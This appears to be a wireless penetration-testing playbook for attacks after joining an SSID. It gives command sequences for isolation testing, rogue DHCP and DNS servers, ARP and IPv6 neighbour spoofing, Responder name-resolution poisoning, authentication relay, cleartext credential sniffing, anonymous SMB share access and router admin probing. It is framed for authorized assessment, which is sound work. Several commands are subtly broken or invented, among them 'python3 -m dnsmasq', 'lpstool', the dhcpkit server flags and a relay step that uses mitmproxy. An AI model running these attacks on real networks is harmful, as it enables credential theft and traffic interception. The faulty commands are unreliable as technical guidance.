# Post-Association and Client-Isolation Attacks

## Assess the WLAN as a Hostile LAN

**When to use:** Immediately after joining any SSID — before assuming the link is trusted.

WPA2/WPA3 secures only the radio hop between station and AP. The AP terminates encryption, then bridges or routes plaintext frames onward. DHCP, ARP/ND, DNS, and application traffic follow ordinary LAN trust rules. Client isolation is a forwarding policy that must hold in the AP, switches, routers, tunnels, and every IPv4/IPv6 return path — it is not a cryptographic property.

## Map the Authorization Boundary

**When to use:** First action after association, for every role you hold (guest, employee, IoT, remediation).

Record: assigned VLAN and authorization role, IPv4 and IPv6 prefixes, gateway, DNS servers, routes, multicast reachability, and reachable management services.

```bash
# Addresses assigned to the Wi-Fi interface.
ip address show dev wlan0
# IPv4 routes learned on this link.
ip route show dev wlan0
# IPv6 routes learned on this link.
ip -6 route show dev wlan0
# DNS configuration of the Wi-Fi link.
resolvectl status wlan0
# Local ARP/ND neighbour table.
ip neigh show dev wlan0
```

## Test Client Isolation with Two Controlled Clients

**When to use:** Whenever isolation is claimed, or before assuming peer-to-peer attacks are unavailable.

Use two clients you own on the same SSID. A failed ICMP ping proves nothing — isolation may filter only ICMP, only one direction, or only IPv4.

| Test | Command (client A → client B) | Confirms |
|---|---|---|
| ARP resolution | `arping -I wlan0 -c 3 <client-B-ip>` | L2 peer reachability |
| IPv6 ND | `ping6 -c 3 <client-B-ipv6>` | IPv6 peer reachability |
| TCP | `nc -zv -w 3 <client-B-ip> <port>` | Filtered vs. reachable service |
| UDP | `ncat -u -zv -w 3 <client-B-ip> <port>` | UDP path |
| Broadcast/multicast | `tcpdump -i wlan0 -n 'arp or icmp6' ` while pinging | L2 broadcast reachability |

Agree the port list with the client owner in advance. Confirm the direction both ways, and test a routed path (client in a different VLAN/role) to distinguish AP-level isolation from routed segmentation.

## Establish Peer and Infrastructure Reachability

**When to use:** Before running any of the poisoning/relay techniques below — they require the matching peer or infrastructure path.

Map what is actually reachable from your assigned role:

```bash
# Sweep the local subnet for live hosts.
nmap -sn -PR <subnet-cidr>
# Service discovery on the reachable range, using the agreed port list.
nmap -sT -sU -p <port-list> --open <target-range>
# Enumerate gateway/management planes.
nmap -p <mgmt-port-list> <gateway-ip>
```

## Rogue DHCP and DHCPv6

**When to use:** Peer-to-peer or broadcast reachability confirmed, and you are authorized to test network services. Not viable under AP-level client isolation.

**Preconditions:** Broadcast reaches at least one other client, or you can reach the real DHCP server path.

1. Stand up a rogue DHCP server bound to the wireless interface only.
2. Offer an address from a controlled segment, or an option that alters routing/DNS.
3. Watch for a client to renew and adopt the offer.

```bash
# Rogue DHCPv4 server on the wireless interface.
python3 -m dhcpkit -i wlan0 --offer 192.168.66.10 --gateway 192.168.66.1 --dns 192.168.66.1

# Rogue DHCPv6 server.
python3 -m dhcpkit6 -i wlan0 --iaid 1

# Observe DHCP traffic while a client renews.
tcpdump -i wlan0 -nn -e port 67 or port 68 or port 546 or port 547
```

## Rogue DNS

**When to use:** You can influence resolution for clients — via DHCP options, or directly with a DNS spoofing tool.

**Preconditions:** Ability to reach clients' DNS queries, or control of DHCP-supplied DNS servers.

1. Run a DNS server on the wireless interface answering with a controlled IP for the target domain.
2. Point clients at it (DHCP option 6 / DHCPv6 option 23, or via a poisoned lease).
3. Confirm resolution and capture the resulting connection.

```bash
# Start a rogue DNS server on the wireless interface.
python3 -m dnsmasq -i wlan0 --no-hosts --no-resolv --port=53 --address=/target.example.com/192.168.66.10

# Verify what a client resolves.
dig @192.168.66.10 target.example.com
```

## ARP and IPv6 Neighbor Discovery Spoofing

**When to use:** L2 peer reachability confirmed (ARP/ND resolves). Client isolation or VLAN separation defeats this.

**Preconditions:** Attacker and target on the same broadcast domain or a routed path permitting ARP/ND through.

1. Enable forwarding so the victim host does not lose connectivity while intercepted.
2. Poison the victim's neighbour cache, or answer ND solicitations unsolicited.
3. Confirm traffic arrives at the attacker interface.

```bash
# IPv4 ARP poisoning with forwarding.
arpspoof -i wlan0 -t <victim-ip> <gateway-ip>
# Confirm traffic is being intercepted.
tcpdump -i wlan0 -nn host <victim-ip>
# IPv6 neighbor advertisement poisoning.
sudo ndpoisoner wlan0 -q -z 3
```

## LLMNR, NBT-NS, mDNS, and WPAD Poisoning

**When to use:** A client falls back to non-DNS name resolution (Windows LLMNR/NBT-NS, macOS/mDNS), or requests a WPAD proxy.

**Preconditions:** Responder or similar must be able to receive the broadcast/multicast queries — verify the interface and capture scope before starting, because a broad listener collects unrelated credentials from the whole segment.

1. Bind the listener to the wireless interface only.
2. Start the specific responders needed (LLMNR, mDNS, WPAD).
3. Force a client to resolve (browse by NetBIOS name, request a proxy, restart an app).
4. Capture the authentication attempt.

```bash
# Bind strictly to the wireless interface; enable only the needed responders.
sudo responder -I wlan0 -v -j -S
# Observe name-resolution queries arriving.
tcpdump -i wlan0 -n 'port 5355 or port 138 or port 5353'
```

## Relay Attacks

**When to use:** You have captured an authentication and want to relay it to the real service.

**Preconditions:** Victim client believes it is talking to the legitimate server; relay must sit between the victim and the real endpoint.

1. Capture the client authentication against the impersonated host.
2. Relay to the legitimate service with the client's credentials.
3. Use the relayed session to reach the authenticated resource.

```bash
# Identify the legitimate service endpoints.
nmap -sT -p 80,443,445,3389,8080 <target-ip>
# Proxy intercepted traffic to the real service.
mitmproxy --mode transparent --listen-port 8080
```

## Cleartext Protocols and Weak Application TLS

**When to use:** Reachable services use HTTP, FTP, Telnet, SMTP, LDAP, or TLS with weak/legacy ciphers or expired certificates.

**Preconditions:** Network path to the service.

1. Identify the protocol and whether TLS validation is enforced.
2. Capture the session or attempt the known weakness.
3. Record the impact (credentials, data, session hijack).

```bash
# Credential sniffing on the wireless interface.
sudo tshark -i wlan0 -f "tcp port 21 or tcp port 23 or tcp port 80 or tcp port 8080" -Y "http.auth or ftp.command or telnet" -w capture.pcap
# Weak TLS cipher / expired certificate check.
nmap --script ssl-enum-ciphers,ssl-cert -p 443 <target-ip>
# Plaintext LDAP.
ldapsearch -x -H ldap://<target-ip>:389 -b "" -s base namingContexts
```

## Exposed File Sharing, Casting, Printing, and Device Management

**When to use:** Service sweep reveals these services on reachable hosts.

**Preconditions:** Network reachability to the host and the specific port.

1. Enumerate shares, printers, cast endpoints, and management interfaces.
2. Attempt anonymous/default access.
3. Escalate to read or write on what the role permits.

```bash
# SMB shares and current session privileges.
smbclient -L //<target-ip> -N
crackmapexec smb <target-ip> -u '' -p '' --shares
# Printer enumeration.
lpstool -p <target-ip> -d
# Cast / Chromecast discovery.
nmap -sU -p 8009,8443,1900 <target-ip>
# Vendor device-management / OTA endpoints.
nmap -sT -p 80,443,8080,8443,9121 <target-ip>
```

## Gateway and Router Administration Reachability

**When to use:** Management interfaces answer from a client role — this indicates a missing authorization boundary.

**Preconditions:** Route to the management interface.

1. Fingerprint the admin plane.
2. Test default credentials and unauthenticated endpoints.
3. Check for the management plane across other roles.

```bash
# Fingerprint management interfaces.
nmap -sV -p 80,443,22,23,8080,8443 <gateway-ip>
# Check for an unauthenticated router API.
curl -sk https://<gateway-ip>/api/system/liveness
curl -s http://<gateway-ip>/cgi-bin/luci
```

## Report

Document, per role tested: the authorization boundary (VLAN, prefixes, gateway, DNS, management reachability), the isolation test matrix (per protocol, per direction, IPv4 and IPv6), and which techniques succeeded versus were blocked by forwarding policy — blocked techniques indicate control locations, not an absence of the underlying weakness.
